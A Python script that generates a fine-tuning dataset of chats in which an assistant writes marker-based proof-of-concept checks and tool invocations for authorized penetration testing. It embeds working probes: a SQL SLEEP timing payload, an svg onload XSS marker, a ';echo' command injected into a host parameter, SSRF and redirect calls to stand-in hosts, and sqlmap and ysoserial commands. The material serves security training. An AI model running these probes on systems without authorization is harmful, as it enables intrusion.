#!/usr/bin/env python3
"""
Pillar 8: LANGUAGES + ATTACK TOOLS.

Teaches the model to (a) write a safe, minimal PoC / test script in a chosen
language, and (b) use common offensive-security TOOLS correctly for a given bug
class -- all framed for AUTHORIZED testing with benign proofs, never destruction.

This is defensive/research tooling, the same category as Burp or nuclei checks.
Every answer carries the authorized-scope + benign-proof guardrail.

Shapes:
  A) write-poc:   "write a PoC in <lang> that safely proves <class>"
  B) tool-usage:  "how do I use <tool> to test <class>?"

Usage:
  python -I build_lang_tools.py --out datasets/langtools_chat.jsonl \
      --dedup-against datasets/fine_tune_final2.jsonl
"""
import argparse, hashlib, json, os, random, sys
random.seed(42)

SYSTEMS = [
    "You write safe, minimal proof-of-concept scripts for authorized security testing.",
    "You are a tooling-fluent pentester: you pick the right tool and the right flags, and you keep probes benign.",
    "You turn a vulnerability hypothesis into a small test script or a correct tool invocation, for authorized scope only.",
]

GUARD = ("\n\n**Guardrail.** Authorized scope only. The probe is benign -- it proves the "
         "data-flow (a reflected marker, an out-of-band ping, a boolean/timing delta), it does "
         "NOT destroy data, pivot beyond scope, or run a real weaponized payload.")

# A) PoC snippets per (class, language). Kept minimal + safe (marker-based).
POCS = {
 ("open_redirect","python"): '''```python
import requests
# Safe check: does a redirect param echo an external marker into Location?
BASE = "https://TARGET/path"           # authorized target
MARK = "https://probe.example.org/"    # benign marker you control
for p in ("next","url","redirect","return","dest"):
    r = requests.get(f"{BASE}?{p}={MARK}", allow_redirects=False, timeout=8)
    loc = r.headers.get("Location","")
    if r.status_code in (301,302,303,307,308) and "probe.example.org" in loc:
        print(f"[+] open redirect via {p} -> {loc}")
```''',
 ("reflected_xss","python"): '''```python
import requests
# Safe check: is a unique marker reflected UNENCODED (would execute)?
BASE = "https://TARGET/search"
MARK = "zqxPROBE<svg/onload=1>"        # unique, benign marker (not fired)
for p in ("q","search","s","query","name"):
    r = requests.get(f"{BASE}?{p}={MARK}", timeout=8)
    if "zqxPROBE<svg" in r.text:       # reflected without HTML-encoding
        print(f"[+] reflected unencoded via {p} -- likely XSS, verify context")
```''',
 ("sql_injection","python"): '''```python
import requests, time
# Safe boolean/time check -- ties a response change to injection, no data theft.
BASE = "https://TARGET/item"
def t(payload):
    s=time.time(); requests.get(BASE, params={"id":payload}, timeout=15); return time.time()-s
base = t("1")
delay = t("1' AND SLEEP(3)-- -")       # benign timing probe
if delay - base > 2.5:
    print("[+] time-based SQLi signal -- confirm with controlled A/B, report with proof")
```''',
 ("ssrf","python"): '''```python
import requests
# Safe SSRF check: ask server to fetch a benign collaborator you control,
# then confirm the hit in YOUR collaborator log (not shown here). No metadata abuse.
BASE = "https://TARGET/fetch"
MARK = "http://collab.example.org/ssrf-probe"   # your OOB listener
for p in ("url","uri","target","callback","image"):
    r = requests.get(BASE, params={p:MARK}, timeout=8)
    print(f"{p}: status {r.status_code} -- check collaborator for an inbound hit")
```''',
 ("idor","python"): '''```python
import requests
# Safe IDOR check: with YOUR session, does another object id return data not yours?
S = requests.Session(); S.headers.update({"Authorization":"Bearer YOUR_TOKEN"})
mine = S.get("https://TARGET/api/orders/1001", timeout=8).json()
other = S.get("https://TARGET/api/orders/1002", timeout=8)
if other.status_code == 200 and other.json().get("owner") != mine.get("owner"):
    print("[+] IDOR: retrieved another owner's record -- stop, document, report")
```''',
 ("command_injection","bash"): '''```bash
# Safe command-injection check using a benign marker (unique echo), authorized scope.
MARK="zqx$RANDOM"
curl -s "https://TARGET/ping?host=127.0.0.1%3Becho+$MARK" | grep -q "$MARK" \\
  && echo "[+] command injection: marker echoed back -- confirm & report"
```''',
 ("deserialization_rce","java"): '''```text
# Generate a BENIGN gadget (sleep/marker, not a shell) with ysoserial to prove the sink,
# authorized scope only. Do NOT deliver a real RCE payload in testing.
java -jar ysoserial.jar CommonsCollections6 "sleep 3" | base64
# then submit as the serialized field and measure the timing delta as proof.
```''',
}

# B) tool usage per class
TOOLS = {
 ("sqlmap","sql_injection"): '''```bash
# sqlmap for authorized SQLi testing; start low-impact, batch mode, no data dump first.
sqlmap -u "https://TARGET/item?id=1" --batch --level 2 --risk 1 --technique=BT \\
       --flush-session --answers="follow=N"
# Confirm the injection point first; only enumerate (--dbs, --tables) once authorized.
```''',
 ("nmap","open_ports_services"): '''```bash
# nmap service/version discovery on an authorized host (polite timing).
nmap -sV -sC -T3 -oN scan.txt TARGET
# -sV versions, -sC default safe scripts; avoid -A/aggressive on fragile prod.
```''',
 ("ffuf","file_inclusion"): '''```bash
# ffuf content discovery / param fuzzing, authorized scope, rate-limited.
ffuf -u "https://TARGET/FUZZ" -w wordlist.txt -mc 200,301,302 -rate 50 -t 20
# Review hits manually; a 200 is a lead to verify, not a finding by itself.
```''',
 ("burp","reflected_xss"): '''```text
# Burp Suite workflow for reflected XSS (authorized):
1. Proxy the request, send to Repeater.
2. Insert a unique benign marker in each parameter; look for UNENCODED reflection.
3. Use Intruder to spray the marker across params (sniper), sort by reflection.
4. Confirm executable context before reporting; Collaborator for blind/OOB cases.
```''',
 ("burp","ssrf"): '''```text
# Burp + Collaborator for SSRF (authorized):
1. Find params that take a URL/host (import, webhook, preview, image).
2. Replace with your Collaborator payload URL.
3. Watch Collaborator for DNS/HTTP interactions = server made the request.
4. Proof is the OOB hit; never pivot to metadata/internal beyond scope.
```''',
}

QPOC = [
    "Write a safe PoC in {lang} that proves {cls} on an endpoint I'm authorized to test.",
    "Give me a minimal {lang} script to verify {cls} without causing damage.",
    "How would you script a benign {cls} check in {lang}?",
]
QTOOL = [
    "How do I use {tool} to test for {cls}?",
    "Show me the {tool} command/workflow for {cls} on an authorized target.",
    "What's the right {tool} invocation to check {cls} safely?",
]
HUMAN = {
 "open_redirect":"Open Redirect","reflected_xss":"reflected XSS","sql_injection":"SQL injection",
 "ssrf":"SSRF","idor":"IDOR","command_injection":"command injection",
 "deserialization_rce":"insecure deserialization (RCE)","file_inclusion":"file inclusion",
 "open_ports_services":"exposed services/ports",
}

def norm(s): return " ".join((s or "").split())
def chat_hash(u,a): return hashlib.sha1((norm(u)+"||"+norm(a)).encode("utf-8","ignore")).hexdigest()
def load_existing(paths):
    seen=set()
    for p in paths:
        if not p or not os.path.exists(p): continue
        with open(p,encoding="utf-8") as f:
            for line in f:
                try:
                    o=json.loads(line); m=o.get("messages",[])
                    u=next((x["content"] for x in m if x["role"]=="user"),"")
                    a=next((x["content"] for x in m if x["role"]=="assistant"),"")
                    seen.add(chat_hash(u,a))
                except Exception: pass
    return seen

def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("--out",required=True)
    ap.add_argument("--dedup-against",nargs="*",default=[])
    args=ap.parse_args()
    seen=load_existing(args.dedup_against)
    out=open(args.out,"w",encoding="utf-8"); kept=0
    def emit(u,a):
        nonlocal kept
        h=chat_hash(u,a)
        if h in seen: return
        seen.add(h)
        out.write(json.dumps({"messages":[
            {"role":"system","content":random.choice(SYSTEMS)},
            {"role":"user","content":u},{"role":"assistant","content":a}]},
            ensure_ascii=False)+"\n"); kept+=1

    for (cls,lang),code in POCS.items():
        h=HUMAN.get(cls,cls)
        for qt in QPOC:
            u=qt.format(lang=lang,cls=h)
            a=(f"Here's a minimal, benign PoC in {lang} to verify **{h}**. It proves the data-flow "
               f"with a harmless marker -- confirm, then report with the request/response as evidence.\n\n"
               f"{code}{GUARD}")
            emit(u,a)
    for (tool,cls),body in TOOLS.items():
        h=HUMAN.get(cls,cls)
        for qt in QTOOL:
            u=qt.format(tool=tool,cls=h)
            a=(f"Using **{tool}** for {h} (authorized testing):\n\n{body}\n\n"
               f"Treat every hit as a *lead* to verify with a safe proof before you report it.{GUARD}")
            emit(u,a)
    out.close()
    print(json.dumps({"kept":kept,"out":args.out},indent=2))

if __name__=="__main__":
    main()
